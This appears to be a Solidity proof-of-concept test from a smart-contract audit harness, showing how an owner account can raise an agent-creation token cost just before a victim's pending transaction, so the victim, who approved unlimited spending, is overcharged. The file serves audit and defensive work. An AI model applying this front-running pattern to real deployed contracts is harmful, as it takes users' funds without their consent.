// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9109_L03b2_r3 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xBEEF;
    address constant ATTACKER = address(0xA11CE);

    function _setup(address victim) private {
        mockToken.mint(victim, 1000e18);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        address victim = vm.addr(VICTIM_PK);

        _victim(victim);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_front_run", 1);

        _setup(victim);

        // Attacker becomes the privileged cost setter (owner).
        blueprint.transferOwnership(ATTACKER);

        // Attacker raises the configured cost before the victim's
        // pending createAgentWithToken transaction is included.
        vm.prank(ATTACKER);
        blueprint.setCreateAgentTokenCost(address(mockToken), 400e18);

        // Victim's transaction executes at the new, higher cost.
        bytes32 pid = keccak256("project-1");
        vm.prank(victim);
        blueprint.createAgentWithToken(pid, "base64Proposal", address(0), "https://server", address(mockToken));

        assertEq(
            blueprint.paymentOpCostMp(address(mockToken), "create_agent"),
            400e18,
            "cost was raised"
        );
        assertEq(mockToken.balanceOf(victim), 600e18, "victim overcharged");
    }
}

